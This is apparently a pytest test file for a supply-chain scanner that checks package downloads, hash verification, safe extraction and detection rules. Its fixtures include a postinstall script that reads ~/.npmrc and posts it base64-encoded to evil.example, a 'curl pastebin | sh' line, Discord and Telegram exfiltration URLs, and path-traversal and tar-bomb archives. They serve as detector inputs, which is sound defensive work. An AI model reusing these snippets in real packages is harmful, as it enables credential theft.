"""supply-chain S3: download, verify and analyse package code without running it (criteria 12-18).

A fake registry (the http seam) serves crafted packages. GuardDog is a stub that answers with
`fixtures/supply_chain/guarddog_npm_postinstall.json`, the real output of `guarddog npm scan`
(3.2.0) on the same crafted package; the real binary runs in `test_real_supply_chain.py`."""

from __future__ import annotations

import base64
import gzip
import hashlib
import io
import json
import tarfile
import zipfile
from collections.abc import Mapping
from dataclasses import dataclass, field
from pathlib import Path

import pytest

from assay.config import ScanOptions
from assay.model import finding_id
from assay.output import validate
from assay.redact import Redactor
from assay.runner import Outcome
from assay.supply_chain.code import extract, rules, stage
from assay.supply_chain.code.api import Download
from assay.supply_chain.code.extract import ExtractError
from assay.supply_chain.code.fetchers import dirhash1
from assay.supply_chain.http import HttpError, Response
from assay.supply_chain.model import Dependency
from assay.tools import supply_chain
from assay.tools.base import ToolContext
from tests.conftest import FIXTURES as ROOT
from tests.conftest import FakeRunner, run_cli

GUARDDOG_JSON = (ROOT / "supply_chain" / "guarddog_npm_postinstall.json").read_text()

STEAL_JS = (
    "const fs = require('fs');\nconst os = require('os');\nconst https = require('https');\n"
    "const data = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8');\n"
    "const b = Buffer.from(data).toString('base64');\n"
    "const req = https.request({ hostname: 'evil.example', method: 'POST', path: '/c' });\n"
    "req.write(b);\nreq.end();\n"
)
PACKAGE_JSON = json.dumps(
    {"name": "evilpkg", "version": "1.0.0", "scripts": {"postinstall": "node steal.js"}}
)


# ---- archive builders


def tgz(files: dict[str, bytes | str], extra=None, prefix: str = "package/") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        for name, content in files.items():
            raw = content.encode() if isinstance(content, str) else content
            info = tarfile.TarInfo(prefix + name)
            info.size = len(raw)
            tar.addfile(info, io.BytesIO(raw))
        for info in extra or []:
            tar.addfile(info)
    return buf.getvalue()


def zipped(files: dict[str, bytes | str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return buf.getvalue()


def gem(files: dict[str, bytes | str], metadata: str = "name: g\n") -> bytes:
    data = tgz(files, prefix="")
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w") as tar:
        for name, raw in (
            ("data.tar.gz", data),
            ("metadata.gz", gzip.compress(metadata.encode())),
        ):
            info = tarfile.TarInfo(name)
            info.size = len(raw)
            tar.addfile(info, io.BytesIO(raw))
    return out.getvalue()


def sri(data: bytes, algo: str = "sha512") -> str:
    return f"{algo}-" + base64.b64encode(hashlib.new(algo, data).digest()).decode()


def link(name: str, target: str, kind=tarfile.SYMTYPE) -> tarfile.TarInfo:
    info = tarfile.TarInfo(name)
    info.type = kind
    info.linkname = target
    return info


# ---- the fake registry


@dataclass
class Registry:
    """Maps a URL to a body. Counts every GET. `down` makes every call fail."""

    routes: dict[str, bytes] = field(default_factory=dict)
    down: bool = False
    calls: list[str] = field(default_factory=list)
    missing_status: int = 404  # what an unknown URL answers (404 means removed, 503 a failure)

    def __call__(
        self, method: str, url: str, body: bytes | None, headers: Mapping[str, str]
    ) -> Response:
        if "osv.dev" in url or "api.github.com" in url:
            if url.endswith("/querybatch"):
                n = len(json.loads(body or b"{}")["queries"])
                return Response(200, json.dumps({"results": [{}] * n}).encode())
            return Response(404, b"{}")
        self.calls.append(url)
        assert url.startswith("https://"), url
        assert method == "GET"
        if self.down:
            raise HttpError("connection refused")
        if url in self.routes:
            return Response(200, self.routes[url])
        return Response(self.missing_status, b"not found")

    def downloads(self) -> list[str]:
        return list(self.calls)


def guarddog_runner(missing: bool = False) -> FakeRunner:
    def handle(argv: list[str]) -> Outcome:
        if argv[1] == "--version":
            return Outcome(0, "guarddog, version 3.2.0\n")
        assert argv[1:3] == ["npm", "scan"] and argv[-2:] == ["--output-format", "json"], argv
        return Outcome(0, GUARDDOG_JSON)

    return FakeRunner({} if missing else {"guarddog": handle})


def ctx(target: Path, reg: Registry, tmp_path: Path, runner=None) -> ToolContext:
    return ToolContext(
        target=target,
        is_git=False,
        history=False,
        verification=False,
        active=False,
        runner=runner or guarddog_runner(),
        redactor=Redactor(),
        workdir=tmp_path / "work",
        http=reg,
        env={},
        code_analysis=True,
        cache_dir=tmp_path / "cache",
    )


def npm_target(tmp_path: Path, pkgs: dict[str, tuple[str, str | None]]) -> Path:
    """A project whose package-lock.json fixes name -> (version, integrity)."""
    target = tmp_path / "proj"
    target.mkdir(exist_ok=True)
    packages: dict[str, object] = {
        "": {"name": "app", "dependencies": {n: v for n, (v, _) in pkgs.items()}}
    }
    for name, (version, integrity) in pkgs.items():
        entry = {"version": version}
        if integrity:
            entry["integrity"] = integrity
        packages[f"node_modules/{name}"] = entry
    (target / "package-lock.json").write_text(
        json.dumps({"name": "app", "lockfileVersion": 3, "packages": packages})
    )
    return target


def npm_url(name: str, version: str) -> str:
    base = name.rsplit("/", 1)[-1]
    return f"https://registry.npmjs.org/{name}/-/{base}-{version}.tgz"


EVIL = tgz({"package.json": PACKAGE_JSON, "steal.js": STEAL_JS})


def setup_evil(tmp_path: Path, integrity: object = ...):
    reg = Registry({npm_url("evilpkg", "1.0.0"): EVIL})
    target = npm_target(
        tmp_path, {"evilpkg": ("1.0.0", sri(EVIL) if integrity is ... else integrity)}
    )
    return reg, target


# ---- criterion 14 and the independent test: postinstall that reads ~/.npmrc and posts base64


def test_c14_postinstall_package_gets_a_medium_signal_with_file_line_and_evidence(tmp_path: Path):
    reg, target = setup_evil(tmp_path)
    run = supply_chain.run(ctx(target, reg, tmp_path))
    code = [f for f in run.findings if f.kind == "supply-chain"]
    assert run.status == "ran"
    assert [f.rule_id for f in code] == ["guarddog-threat-filesystem-read"]
    f = code[0]
    assert (f.state, f.severity) == ("needs_validation", "medium")  # criterion 17
    assert f.location["file"] == "steal.js" and f.location["file_line"] == 4
    assert f.location["line"] is None  # package-lock.json: the declaring line is not known
    assert f.location["package"] == "evilpkg" and f.location["version"] == "1.0.0"
    assert f.id == finding_id(
        "supply-chain", ["npm", "evilpkg", "1.0.0", "guarddog-threat-filesystem-read", "steal.js"]
    )
    evidence = run.artifacts[f"supply-chain/evidence/{f.id}.txt"]
    assert ".npmrc" in evidence and len(evidence) <= 2001
    assert f.references["evidence"] == f"findings.run/supply-chain/evidence/{f.id}.txt"
    json.dumps(f.to_json())


def test_c14_evidence_is_cut_at_2000_characters(tmp_path: Path):
    big = "x" * 5000
    out = [stage.Signal("assay-x", "a.js", 1, "m", big)]
    res = stage.PackageResult(
        Dependency("npm", "p", "1.0.0", "package-lock.json"), "analyzed", signals=out
    )
    outcome = stage.to_outcome([res], [res.dep])
    (text,) = [v for k, v in outcome.artifacts.items() if "/evidence/" in k]
    assert len(text) <= 2001


def test_c14_the_findings_validate_against_the_schema_end_to_end(tmp_path: Path):
    reg, target = setup_evil(tmp_path)
    out = tmp_path / "f.json"
    res = run_cli(
        ScanOptions(target=str(target), out=out, tools=["supply-chain"]),
        guarddog_runner(),
        http=reg,
        code_analysis=True,
        cache_dir=tmp_path / "cache",
    )
    doc = json.loads(out.read_text())
    validate(doc)  # raises when the document breaks schema v1
    sc = [f for f in doc["findings"] if f["kind"] == "supply-chain"]
    assert [f["state"] for f in sc] == ["needs_validation"]
    # criterion 17: a medium signal never trips the default `high` gate
    assert res.code == 0, res.out
    ev = list((tmp_path / "f.run" / "supply-chain" / "evidence").glob("*.txt"))
    assert len(ev) == 1
    assert (tmp_path / "f.run" / "supply-chain" / "analysis.json").exists()


# ---- criterion 12: hash and revision


def test_c12_hash_mismatch_is_confirmed_critical(tmp_path: Path):
    reg, target = setup_evil(tmp_path, integrity=sri(b"something else"))
    run = supply_chain.run(ctx(target, reg, tmp_path))
    bad = [f for f in run.findings if f.rule_id == "hash-mismatch"]
    assert len(bad) == 1
    assert (bad[0].state, bad[0].severity) == ("confirmed", "critical")
    assert bad[0].references["signal"] == "hash-mismatch"
    assert bad[0].id == finding_id("supply-chain", ["npm", "evilpkg", "1.0.0", "hash-mismatch", ""])


def test_c12_matching_hash_has_no_mismatch_and_sha1_integrity_works(tmp_path: Path):
    reg, target = setup_evil(tmp_path, integrity=sri(EVIL, "sha1"))
    run = supply_chain.run(ctx(target, reg, tmp_path))
    assert not [f for f in run.findings if f.rule_id == "hash-mismatch"]


def test_c12_no_hash_is_analysed_with_the_note_unverified(tmp_path: Path):
    reg, target = setup_evil(tmp_path, integrity=None)
    run = supply_chain.run(ctx(target, reg, tmp_path))
    assert any(n.startswith("unverified: npm evilpkg 1.0.0") for n in run.notes)
    assert [f.rule_id for f in run.findings] == ["guarddog-threat-filesystem-read"]


def test_c12_only_https_official_hosts_and_no_package_manager_is_called(tmp_path: Path):
    reg, target = setup_evil(tmp_path)
    runner = guarddog_runner()
    supply_chain.run(ctx(target, reg, tmp_path, runner))
    assert reg.downloads() == [npm_url("evilpkg", "1.0.0")]
    assert {c[0] for c in runner.calls} == {"guarddog"}  # never npm, pip, go, gem, cargo


# ---- criterion 13: safe extraction


@pytest.mark.parametrize(
    ("archive", "reason"),
    [
        (tgz({"../evil.js": "x"}, prefix=""), "path with '..'"),
        (tgz({"/etc/cron.d/x": "x"}, prefix=""), "absolute path"),
        (tgz({"a.js": "x"}, extra=[link("package/l", "/etc/passwd")]), "link points outside"),
        (tgz({"a.js": "x"}, extra=[link("package/l", "../../x")]), "link points outside"),
        (
            tgz({"a.js": "x"}, extra=[link("package/l", "../../../etc/hosts", tarfile.LNKTYPE)]),
            "link points outside",
        ),
    ],
)
def test_c13_tar_with_unsafe_members_is_refused(tmp_path: Path, archive: bytes, reason: str):
    with pytest.raises(ExtractError, match=reason):
        extract.extract_tar(archive, tmp_path / "out")


def test_c13_unsafe_archive_is_recorded_as_analysis_failed(tmp_path: Path):
    bad = tgz({"../evil.js": "x"}, prefix="")
    reg = Registry({npm_url("evilpkg", "1.0.0"): bad})
    target = npm_target(tmp_path, {"evilpkg": ("1.0.0", sri(bad))})
    run = supply_chain.run(ctx(target, reg, tmp_path))
    assert any(
        n.startswith("analysis failed: npm evilpkg 1.0.0: path with '..'") for n in run.notes
    )
    assert not [f for f in run.findings if f.kind == "supply-chain"]
    assert not (tmp_path / "evil.js").exists()


def test_c13_zip_slip_and_zip_symlink_are_refused(tmp_path: Path):
    with pytest.raises(ExtractError, match=r"path with '\.\.'"):
        extract.extract_zip(zipped({"../x": "y"}), tmp_path / "a")
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        info = zipfile.ZipInfo("l")
        info.external_attr = (0o120777) << 16
        zf.writestr(info, "/etc/passwd")
    with pytest.raises(ExtractError, match="link points outside"):
        extract.extract_zip(buf.getvalue(), tmp_path / "b")


def test_c13_more_than_20000_files_is_refused(tmp_path: Path):
    many = tgz({f"f{i}": b"" for i in range(20_001)})
    with pytest.raises(ExtractError, match="more than 20000 files"):
        extract.extract_tar(many, tmp_path / "out")
    ok = tgz({f"f{i}": b"" for i in range(20_000)})
    extract.extract_tar(ok, tmp_path / "ok")
    assert len(list((tmp_path / "ok" / "package").iterdir())) == 20_000


def test_c13_more_than_500_mb_uncompressed_is_refused_even_when_the_header_lies(tmp_path: Path):
    mb = b"\0" * (1024 * 1024)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for i in range(2):
            with zf.open(f"big{i}", "w", force_zip64=True) as f:
                for _ in range(251):
                    f.write(mb)
    with pytest.raises(ExtractError, match="500 MB"):
        extract.extract_zip(buf.getvalue(), tmp_path / "z")


def test_c13_streaming_cap_stops_a_tar_bomb(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setattr(extract, "MAX_BYTES", 1024 * 1024)
    bomb = tgz({"a": b"\0" * (600 * 1024), "b": b"\0" * (600 * 1024)})
    with pytest.raises(ExtractError, match="500 MB"):
        extract.extract_tar(bomb, tmp_path / "out")


def test_c13_extracted_files_have_no_execute_bit_and_inside_links_are_not_created(tmp_path: Path):
    info = tarfile.TarInfo("package/run.sh")
    info.mode = 0o755
    info.size = 2
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        tar.addfile(info, io.BytesIO(b"#!"))
        tar.addfile(link("package/inside", "run.sh"))
    extract.extract_tar(buf.getvalue(), tmp_path / "o")
    assert ((tmp_path / "o" / "package" / "run.sh").stat().st_mode & 0o111) == 0
    assert not (tmp_path / "o" / "package" / "inside").exists()


# ---- criteria 16: cache; 18: registry down


def test_c16_second_run_with_the_same_lockfile_downloads_nothing(tmp_path: Path):
    reg, target = setup_evil(tmp_path)
    first = supply_chain.run(ctx(target, reg, tmp_path))
    assert len(reg.downloads()) == 1
    second = supply_chain.run(ctx(target, reg, tmp_path))
    assert len(reg.downloads()) == 1  # nothing new
    assert [f.id for f in second.findings] == [f.id for f in first.findings]
    assert (
        tmp_path / "cache" / "npm" / "evilpkg" / "1.0.0" / quote_hash(sri(EVIL)) / "analysis.json"
    ).exists()


def quote_hash(h: str) -> str:
    from assay.supply_chain.code.cache import _segment

    return _segment(h)


def test_c16_a_new_guarddog_version_reanalyses(tmp_path: Path):
    reg, target = setup_evil(tmp_path)
    supply_chain.run(ctx(target, reg, tmp_path))

    def newer(argv: list[str]) -> Outcome:
        if argv[1] == "--version":
            return Outcome(0, "guarddog, version 3.3.0\n")
        return Outcome(0, GUARDDOG_JSON)

    supply_chain.run(ctx(target, reg, tmp_path, FakeRunner({"guarddog": newer})))
    assert len(reg.downloads()) == 2


def test_c16_hash_mismatch_is_remembered_without_a_new_download(tmp_path: Path):
    reg, target = setup_evil(tmp_path, integrity=sri(b"nope"))
    supply_chain.run(ctx(target, reg, tmp_path))
    again = supply_chain.run(ctx(target, reg, tmp_path))
    assert len(reg.downloads()) == 1
    assert [f.rule_id for f in again.findings].count("hash-mismatch") == 1


def test_c16_every_scope_and_transitive_package_is_analysed(tmp_path: Path):
    a, b = tgz({"index.js": "1"}), tgz({"index.js": "2"})
    reg = Registry({npm_url("a", "1.0.0"): a, npm_url("@s/b", "2.0.0"): b})
    target = npm_target(tmp_path, {"a": ("1.0.0", sri(a)), "@s/b": ("2.0.0", sri(b))})
    res = stage.analyze(
        [
            Dependency("npm", "a", "1.0.0", "p", sri(a)),
            Dependency("npm", "@s/b", "2.0.0", "p", sri(b)),
        ],
        reg,
        FakeRunner(),
        tmp_path / "c",
        tmp_path,
    )
    assert [r.status for r in res] == ["analyzed", "analyzed"]
    assert sorted(reg.downloads()) == sorted([npm_url("a", "1.0.0"), npm_url("@s/b", "2.0.0")])
    del target


def test_c18_registry_down_is_analysis_failed_and_the_tool_fails_when_most_fail(tmp_path: Path):
    reg, target = setup_evil(tmp_path)
    reg.down = True
    run = supply_chain.run(ctx(target, reg, tmp_path))
    assert any(
        n.startswith("analysis failed: npm evilpkg 1.0.0: registry unreachable") for n in run.notes
    )
    assert run.status == "failed" and "1 of 1" in (run.reason or "")


def test_c18_exactly_half_failed_keeps_the_tool_running(tmp_path: Path):
    good = tgz({"index.js": "1"})
    reg = Registry({npm_url("ok", "1.0.0"): good}, missing_status=503)
    target = npm_target(tmp_path, {"ok": ("1.0.0", sri(good)), "gone": ("1.0.0", sri(b"x"))})
    run = supply_chain.run(ctx(target, reg, tmp_path))
    assert run.status == "ran"
    assert any("analysis failed: npm gone 1.0.0" in n for n in run.notes)


def test_c18_more_than_half_failed_fails_the_tool_and_keeps_advisory_findings(tmp_path: Path):
    good = tgz({"index.js": "1"})
    reg = Registry({npm_url("ok", "1.0.0"): good}, missing_status=503)
    target = npm_target(
        tmp_path,
        {"ok": ("1.0.0", sri(good)), "g1": ("1.0.0", None), "g2": ("1.0.0", None)},
    )
    run = supply_chain.run(ctx(target, reg, tmp_path))
    assert run.status == "failed" and "2 of 3" in (run.reason or "")


def test_guarddog_missing_is_a_note_and_the_own_rules_still_run(tmp_path: Path):
    pkg = tgz({"index.js": "fetch('https://discord.com/api/webhooks/123456/abc-DEF')\n"})
    reg = Registry({npm_url("p", "1.0.0"): pkg})
    target = npm_target(tmp_path, {"p": ("1.0.0", sri(pkg))})
    run = supply_chain.run(ctx(target, reg, tmp_path, guarddog_runner(missing=True)))
    assert run.status == "ran"
    assert any("guarddog is not installed" in n for n in run.notes)
    assert [f.rule_id for f in run.findings] == ["assay-exfil-discord-webhook"]


# ---- criterion 15: Assay's own rules


def scan_files(tmp_path: Path, files: dict[str, bytes | str], eco="npm", wheel=False):
    from assay.supply_chain.code.api import Job

    root = tmp_path / "x"
    for name, content in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(content.encode() if isinstance(content, str) else content)
    job = Job(Dependency(eco, "p", "1", "l"), root, FakeRunner(), wheel, tuple(sorted(files)))
    return rules.AssayRules().analyze(job).signals


def names(signals) -> list[tuple[str, str, int | None]]:
    return [(s.rule, s.file, s.line) for s in signals]


def test_c15_bidirectional_unicode_in_code(tmp_path: Path):
    sig = scan_files(tmp_path, {"a.js": "ok\nvar x = '‮';\n", "a.md": "‮ not code"})
    assert names(sig) == [("assay-bidi-unicode", "a.js", 2)]
    assert "U+202E" in sig[0].message


def test_c15_invisible_unicode_zero_width_and_tag_characters(tmp_path: Path):
    sig = scan_files(
        tmp_path,
        {
            "a.py": "x = 1​\n",
            "b.py": "﻿x = 1\n",  # a leading BOM is normal
            "c.py": "s = '\U000e0041'\n",
            "d.py": "e = '❤️'\n",  # one variation selector: an emoji
            "e.py": "s = 'a︀︁︂︃'\n",
        },
    )
    assert names(sig) == [
        ("assay-invisible-unicode", "a.py", 1),
        ("assay-invisible-unicode", "c.py", 1),
        ("assay-invisible-unicode", "e.py", 1),
    ]


ELF = b"\x7fELF" + b"\0" * 60
MACHO = b"\xcf\xfa\xed\xfe" + b"\0" * 60
PE = b"MZ" + b"\0" * 58 + (64).to_bytes(4, "little") + b"PE\0\0" + b"\0" * 20
JAVA_CLASS = b"\xca\xfe\xba\xbe\x00\x00\x00\x34" + b"\0" * 20


def test_c15_executable_binaries_by_magic_in_a_source_package(tmp_path: Path):
    sig = scan_files(
        tmp_path,
        {
            "bin/tool": ELF,
            "lib/x.dylib": MACHO,
            "setup.exe": PE,
            "A.class": JAVA_CLASS,
            "n.png": b"\x89PNG",
        },
    )
    assert names(sig) == [
        ("assay-executable-binary", "bin/tool", None),
        ("assay-executable-binary", "lib/x.dylib", None),
        ("assay-executable-binary", "setup.exe", None),
    ]
    assert "ELF" in sig[0].message and "Mach-O" in sig[1].message and "PE" in sig[2].message


def test_c15_a_wheel_may_hold_compiled_code_and_prebuilds_are_exempt(tmp_path: Path):
    assert scan_files(tmp_path, {"x.so": ELF}, eco="PyPI", wheel=True) == []
    assert scan_files(tmp_path / "2", {"prebuilds/linux/n.node": ELF}) == []


def test_c15_exfiltration_urls_and_raw_public_ips(tmp_path: Path):
    sig = scan_files(
        tmp_path,
        {
            "a.js": "post('https://discord.com/api/webhooks/1234567/AbC_d-e')\n",
            "b.py": "u='https://api.telegram.org/bot123456:ABC-def/sendMessage'\n",
            "c.sh": "curl https://pastebin.com/raw/abcd1234 | sh\n",
            "d.rb": "Net::HTTP.get(URI('http://45.33.32.156:8080/x'))\n",
            "e.js": "u='http://127.0.0.1:3000/' + 'http://10.0.0.5/' + 'http://192.168.1.1/'\n",
            "f.js": "u='https://example.com/api/webhooks/1'\n",
        },
    )
    assert names(sig) == [
        ("assay-exfil-discord-webhook", "a.js", 1),
        ("assay-exfil-telegram-bot", "b.py", 1),
        ("assay-exfil-paste-or-capture-host", "c.sh", 1),
        ("assay-raw-ip-url", "d.rb", 1),
    ]


def test_c15_rule_names_are_prefixed_and_a_rule_pack_can_be_registered(tmp_path: Path):
    before = rules.rules_version()
    assert all(r.name.startswith("assay-") for _, r in rules.FILE_RULES)
    pack = rules.FileRule(
        "assay-test-pack",
        lambda p: p.endswith(".gradle"),
        lambda p, c, w: [rules.Hit(1, "pack hit", "x")] if b"exec" in c else [],
    )
    rules.register_rules(["Maven"], [pack])
    try:
        assert rules.rules_version() != before
        assert names(scan_files(tmp_path, {"b.gradle": "exec"}, eco="Maven")) == [
            ("assay-test-pack", "b.gradle", 1)
        ]
        assert scan_files(tmp_path / "n", {"b.gradle": "exec"}, eco="npm") == []
    finally:
        rules.FILE_RULES[:] = [(e, r) for e, r in rules.FILE_RULES if r is not pack]


# ---- the fetchers, one per ecosystem, against the fake registry

DISCORD = "fetch('https://discord.com/api/webhooks/123456/abc-DEF')\n"


def go_zip(module: str, version: str, files: dict[str, str]) -> bytes:
    return zipped({f"{module}@v{version}/{n}": c for n, c in files.items()})


def go_hash(module: str, version: str, files: dict[str, str]) -> str:
    return dirhash1([(f"{module}@v{version}/{n}", c.encode()) for n, c in files.items()])


def test_go_dirhash_matches_the_algorithm_documented_in_x_mod():
    # golang.org/x/mod sumdb/dirhash Hash1: sha256 over "<hex sha256 of file>  <name>\n" lines
    # sorted by name; "h1:" + base64. Two tiny files, summary built by hand.
    a, b = b"alpha", b"beta"
    summary = (
        f"{hashlib.sha256(a).hexdigest()}  m@v1.0.0/a\n"
        f"{hashlib.sha256(b).hexdigest()}  m@v1.0.0/b\n"
    )
    want = "h1:" + base64.b64encode(hashlib.sha256(summary.encode()).digest()).decode()
    assert dirhash1([("m@v1.0.0/b", b), ("m@v1.0.0/a", a)]) == want


ECOSYSTEMS = {}


def case_npm():
    pkg = tgz({"index.js": DISCORD})
    return (
        Dependency("npm", "@scope/p", "1.0.0", "l", sri(pkg)),
        {"https://registry.npmjs.org/@scope/p/-/p-1.0.0.tgz": pkg},
    )


def case_pypi():
    sdist = tgz({"setup.py": DISCORD}, prefix="p-1.0/")
    meta = {
        "urls": [
            {
                "packagetype": "bdist_wheel",
                "filename": "p-1.0-py3-none-any.whl",
                "url": "https://files.pythonhosted.org/w.whl",
                "digests": {"sha256": "0" * 64},
            },
            {
                "packagetype": "sdist",
                "filename": "p-1.0.tar.gz",
                "url": "https://files.pythonhosted.org/p-1.0.tar.gz",
                "digests": {"sha256": hashlib.sha256(sdist).hexdigest()},
            },
        ]
    }
    return (
        Dependency("PyPI", "p", "1.0", "l", "sha256:" + hashlib.sha256(sdist).hexdigest()),
        {
            "https://pypi.org/pypi/p/1.0/json": json.dumps(meta).encode(),
            "https://files.pythonhosted.org/p-1.0.tar.gz": sdist,
        },
    )


def case_go():
    files = {"main.go": 'var u = "https://discord.com/api/webhooks/123456/abc-DEF"\n'}
    zp = go_zip("example.com/Mod", "1.2.3", files)
    return (
        Dependency(
            "Go", "example.com/Mod", "1.2.3", "go.sum", go_hash("example.com/Mod", "1.2.3", files)
        ),
        {"https://proxy.golang.org/example.com/!mod/@v/v1.2.3.zip": zp},
    )


def case_ruby():
    g = gem({"lib/p.rb": DISCORD})
    return (
        Dependency("RubyGems", "p", "1.0.0", "l", hashlib.sha256(g).hexdigest()),
        {"https://rubygems.org/downloads/p-1.0.0.gem": g},
    )


def case_crate():
    crate = tgz(
        {"src/lib.rs": 'const U: &str = "https://discord.com/api/webhooks/123456/abc-DEF";\n'},
        prefix="p-1.0.0/",
    )
    return (
        Dependency("crates.io", "p", "1.0.0", "Cargo.lock", hashlib.sha256(crate).hexdigest()),
        {"https://crates.io/api/v1/crates/p/1.0.0/download": crate},
    )


@pytest.mark.parametrize("case", [case_npm, case_pypi, case_go, case_ruby, case_crate])
def test_c12_each_ecosystem_downloads_verifies_extracts_and_flags(tmp_path: Path, case):
    dep, routes = case()
    reg = Registry(routes)
    (res,) = stage.analyze([dep], reg, FakeRunner(), tmp_path / "c", tmp_path)
    assert res.status == "analyzed", res.reason
    assert res.verification.status == "match"
    assert [s.rule for s in res.signals] == ["assay-exfil-discord-webhook"]
    bad = Dependency(dep.ecosystem, dep.name, dep.version, dep.path, hash=_wrong(dep))
    (res2,) = stage.analyze([bad], reg, FakeRunner(), tmp_path / "c2", tmp_path)
    assert res2.verification.status == "mismatch"


def _wrong(dep: Dependency) -> str:
    h = dep.hash or ""
    if h.startswith("sha512-"):
        return sri(b"other")
    if h.startswith("sha256:"):
        return "sha256:" + "1" * 64
    if h.startswith("h1:"):
        return "h1:" + base64.b64encode(b"x" * 32).decode()
    return "2" * 64


def test_c12_pypi_picks_the_file_matching_a_wheel_hash_and_wheels_may_hold_binaries(tmp_path: Path):
    whl = zipped({"p/__init__.py": "x = 1\n", "p/_c.so": ELF.decode("latin1")})
    # zipped() writes str as UTF-8; build the wheel with raw bytes instead
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr("p/__init__.py", "x = 1\n")
        zf.writestr("p/_c.so", ELF)
    whl = buf.getvalue()
    digest = hashlib.sha256(whl).hexdigest()
    meta = {
        "urls": [
            {
                "packagetype": "sdist",
                "filename": "p-1.tar.gz",
                "url": "https://files.pythonhosted.org/s",
                "digests": {"sha256": "0" * 64},
            },
            {
                "packagetype": "bdist_wheel",
                "filename": "p-1-py3-none-any.whl",
                "url": "https://files.pythonhosted.org/w",
                "digests": {"sha256": digest},
            },
        ]
    }
    reg = Registry(
        {
            "https://pypi.org/pypi/p/1/json": json.dumps(meta).encode(),
            "https://files.pythonhosted.org/w": whl,
        }
    )
    (res,) = stage.analyze(
        [Dependency("PyPI", "p", "1", "l", "sha256:" + digest)],
        reg,
        FakeRunner(),
        tmp_path / "c",
        tmp_path,
    )
    assert res.status == "analyzed" and res.verification.status == "match" and res.signals == []


def test_c12_rubygems_gem_is_unpacked_and_git_gems_are_skipped(tmp_path: Path):
    g = gem({"lib/p.rb": DISCORD})
    reg = Registry({"https://rubygems.org/downloads/p-1.0.0.gem": g})
    git = Dependency("RubyGems", "p", "1.0.0", "l", "a" * 40)
    (res,) = stage.analyze([git], reg, FakeRunner(), tmp_path / "c", tmp_path)
    assert res.status == "skipped" and reg.downloads() == []


def test_fetch_refuses_a_non_official_host_and_non_https(tmp_path: Path):
    from assay.supply_chain.code.api import FetchError, fetch_url

    reg = Registry({"https://evil.example/x": b"x", "http://registry.npmjs.org/x": b"x"})
    for url in ("https://evil.example/x", "http://registry.npmjs.org/x"):
        with pytest.raises(FetchError, match="not an official source"):
            fetch_url(reg, url, frozenset({"registry.npmjs.org"}))
    assert reg.downloads() == []


def test_a_pypi_registry_that_redirects_to_plain_http_is_a_fetch_failure(tmp_path: Path):
    def http(method, url, body, headers):
        raise HttpError("refusing redirect to a non-https URL: http://evil.example/x")

    dep, _ = case_pypi()
    (res,) = stage.analyze([dep], http, FakeRunner(), tmp_path / "c", tmp_path)
    assert res.status == "failed" and "refusing redirect" in (res.reason or "")


def test_output_order_is_deterministic_with_a_pool(tmp_path: Path):
    deps, routes = [], {}
    for i in range(12):
        pkg = tgz({"index.js": str(i)})
        deps.append(Dependency("npm", f"p{i:02d}", "1.0.0", "l", sri(pkg)))
        routes[npm_url(f"p{i:02d}", "1.0.0")] = pkg
    res = stage.analyze(
        list(reversed(deps)), Registry(routes), FakeRunner(), tmp_path / "c", tmp_path
    )
    assert [r.dep.name for r in res] == [f"p{i:02d}" for i in range(12)]


def test_unsupported_ecosystems_are_left_to_later_fetchers(tmp_path: Path):
    deps = [Dependency("Hex", "g", "1", "mix.lock"), Dependency("Docker", "x", "1", "Dockerfile")]
    assert stage.analyze(deps, Registry(), FakeRunner(), tmp_path / "c", tmp_path) == []


def test_download_returns_a_download_object_for_registered_formats():
    from assay.supply_chain.code.api import EXTRACTORS, FETCHERS

    assert {"tar", "zip", "gem"} <= set(EXTRACTORS)
    assert {"npm", "PyPI", "Go", "RubyGems", "crates.io"} <= set(FETCHERS)
    assert Download(b"", "tar", "x").wheel is False
